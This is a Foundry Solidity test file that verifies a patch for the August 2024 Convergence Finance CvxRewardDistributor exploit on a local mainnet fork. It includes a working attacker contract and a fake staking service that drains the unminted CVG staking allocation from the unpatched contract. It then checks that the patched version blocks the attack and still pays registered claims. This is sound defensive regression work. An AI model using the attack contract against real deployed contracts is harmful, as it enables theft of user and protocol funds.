// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Convergence Finance CvxRewardDistributor exploit (Aug 2024).
//
// The fix (patch/fix.diff): claimMultipleStaking() requires
// cvgControlTower.isStakingContract(address(cvxStaking)) for every entry of the
// caller-supplied claimContracts array before calling claimCvgCvxMultiple() on it.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/...) compiled with the on-chain implementation's exact compiler settings;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode. The proxy 0x2b08... delegatecalls into it.
//
// Run: _shared/run_poc.sh 2024-08-Convergence_exp --match-path test/Convergence_patch.sol -vv

interface IERC20Like {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
}

interface ICvgLike is IERC20Like {
    function mintedStaking() external view returns (uint256);
    function MAX_STAKING() external view returns (uint256);
}

interface IControlTowerLike {
    function isStakingContract(address) external view returns (bool);
}

interface IPatchCommonStruct {
    struct TokenAmount {
        IERC20Like token;
        uint256 amount;
    }
}

interface IStakingServiceLike {
    function claimCvgCvxMultiple(address account) external returns (uint256, IPatchCommonStruct.TokenAmount[] memory);
}

interface IDistributorLike {
    function claimMultipleStaking(
        IStakingServiceLike[] calldata claimContracts,
        address _account,
        uint256 _minCvgCvxAmountOut,
        bool _isConvert,
        uint256 cvxRewardCount
    ) external;
}

IDistributorLike constant DISTRIBUTOR = IDistributorLike(0x2b083beaaC310CC5E190B1d2507038CcB03E7606); // proxy
address constant DISTRIBUTOR_IMPL = 0x47c69e8c909ce626Af73c955A5e34A20B7c71f19;
ICvgLike constant CVG = ICvgLike(0x97efFB790f2fbB701D88f89DB4521348A2B77be8);
IControlTowerLike constant CONTROL_TOWER = IControlTowerLike(0xB0Afc8363b8F36E0ccE5D54251e20720FfaeaeE7);

/// The DeFiHackLabs attack from test/Convergence_exp.sol (the body of testExploit()),
/// moved into its own contract so it can run against both versions.
contract ConvergenceAttacker {
    function run() external {
        FakeStakingService mock = new FakeStakingService();
        IStakingServiceLike[] memory claimContracts = new IStakingServiceLike[](1);
        claimContracts[0] = IStakingServiceLike(address(mock));
        DISTRIBUTOR.claimMultipleStaking(claimContracts, address(this), 1, true, 1);
    }
}

/// The PoC's `Mock`: reports a fabricated claimable amount.
contract FakeStakingService {
    function claimCvgCvxMultiple(address) external view returns (uint256, IPatchCommonStruct.TokenAmount[] memory) {
        IPatchCommonStruct.TokenAmount[] memory tokenAmount = new IPatchCommonStruct.TokenAmount[](0);
        return (type(uint256).max - CVG.totalSupply(), tokenAmount);
    }
}

/// Stand-in for a genuine Convex staking service: only the distributor may claim through
/// it, and it reports a fixed accrued reward. The test registers it in the control tower
/// the way the DAO registers real staking services.
contract HonestStakingService {
    uint256 public immutable accrued;

    constructor(uint256 _accrued) {
        accrued = _accrued;
    }

    function claimCvgCvxMultiple(address) external view returns (uint256, IPatchCommonStruct.TokenAmount[] memory) {
        require(msg.sender == address(DISTRIBUTOR), "NOT_CVX_REWARD_DISTRIBUTOR");
        return (accrued, new IPatchCommonStruct.TokenAmount[](0));
    }
}

contract ConvergencePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x47c69e8c909ce626af73c955a5e34a20b7c71f19.hex";
    /// CvgControlTowerV2.isStakingContract mapping (behind the 0xB0Afc8... proxy) is at slot 172.
    uint256 constant IS_STAKING_CONTRACT_SLOT = 172;
    /// The fork state already has code at this test contract's first CREATE address
    /// (the original test fails with CreateCollision), so helpers are deployed with CREATE2.
    bytes32 constant SALT = bytes32(uint256(0xc0ffee));

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 20_434_450 - 1);
        vm.label(address(DISTRIBUTOR), "CvxRewardDistributor (proxy)");
        vm.label(DISTRIBUTOR_IMPL, "CvxRewardDistributor (impl)");
        vm.label(address(CVG), "CVG");
        vm.label(address(CONTROL_TOWER), "CvgControlTower");
    }

    function _applyPatch() internal {
        vm.etch(DISTRIBUTOR_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _registerStakingContract(address service) internal {
        vm.store(
            address(CONTROL_TOWER),
            keccak256(abi.encode(service, IS_STAKING_CONTRACT_SLOT)),
            bytes32(uint256(1))
        );
        assertTrue(CONTROL_TOWER.isStakingContract(service), "service registered");
    }

    /// Control: on the original implementation the fake service mints the whole remaining
    /// staking allocation to the attacker.
    function test_vulnerable_fakeServiceMintsStakingAllocation() public {
        uint256 remaining = CVG.MAX_STAKING() - CVG.mintedStaking();
        uint256 supplyBefore = CVG.totalSupply();
        ConvergenceAttacker attacker = new ConvergenceAttacker{salt: SALT}();
        attacker.run();
        uint256 stolen = CVG.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker CVG", stolen, 18);
        assertEq(stolen, remaining, "attacker gets the entire unminted staking allocation");
        assertEq(stolen, 58_718_395_056_818_121_904_518_498);
        assertEq(CVG.mintedStaking(), CVG.MAX_STAKING(), "staking allocation exhausted");
        assertEq(CVG.totalSupply(), supplyBefore + stolen);
    }

    /// Patched: the same attack reverts with NOT_STAKING and nothing is minted.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 mintedBefore = CVG.mintedStaking();
        uint256 supplyBefore = CVG.totalSupply();
        ConvergenceAttacker attacker = new ConvergenceAttacker{salt: SALT}();

        vm.expectRevert(bytes("NOT_STAKING"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker CVG", CVG.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: mintedStaking (unchanged)", CVG.mintedStaking(), 18);
        assertEq(CVG.balanceOf(address(attacker)), 0, "no CVG minted to the attacker");
        assertEq(CVG.mintedStaking(), mintedBefore, "staking allocation untouched");
        assertEq(CVG.totalSupply(), supplyBefore, "total supply unchanged");
    }

    /// Patched: a user claiming through a registered staking service still gets exactly
    /// the reward that service reports, minted from the staking allocation.
    function test_patched_registeredServiceClaimStillMints() public {
        _applyPatch();
        uint256 reward = 1_234 ether;
        HonestStakingService service = new HonestStakingService{salt: SALT}(reward);
        _registerStakingContract(address(service));

        address alice = makeAddr("alice");
        IStakingServiceLike[] memory claimContracts = new IStakingServiceLike[](1);
        claimContracts[0] = IStakingServiceLike(address(service));
        uint256 mintedBefore = CVG.mintedStaking();

        vm.prank(alice);
        DISTRIBUTOR.claimMultipleStaking(claimContracts, alice, 0, true, 1);

        emit log_named_decimal_uint("patched: alice CVG claimed via registered service", CVG.balanceOf(alice), 18);
        assertEq(CVG.balanceOf(alice), reward, "alice receives her reward");
        assertEq(CVG.mintedStaking(), mintedBefore + reward, "minted from the staking allocation");
    }

    /// Patched: one unregistered entry anywhere in the list rejects the whole batch, so a
    /// fake service cannot ride along with a genuine one.
    function test_patched_unregisteredEntryInBatchRejected() public {
        _applyPatch();
        HonestStakingService service = new HonestStakingService{salt: SALT}(1 ether);
        _registerStakingContract(address(service));
        FakeStakingService fake = new FakeStakingService{salt: SALT}();

        IStakingServiceLike[] memory claimContracts = new IStakingServiceLike[](2);
        claimContracts[0] = IStakingServiceLike(address(service));
        claimContracts[1] = IStakingServiceLike(address(fake));
        uint256 mintedBefore = CVG.mintedStaking();

        vm.expectRevert(bytes("NOT_STAKING"));
        DISTRIBUTOR.claimMultipleStaking(claimContracts, address(this), 0, false, 1);
        assertEq(CVG.mintedStaking(), mintedBefore, "nothing minted");
    }
}
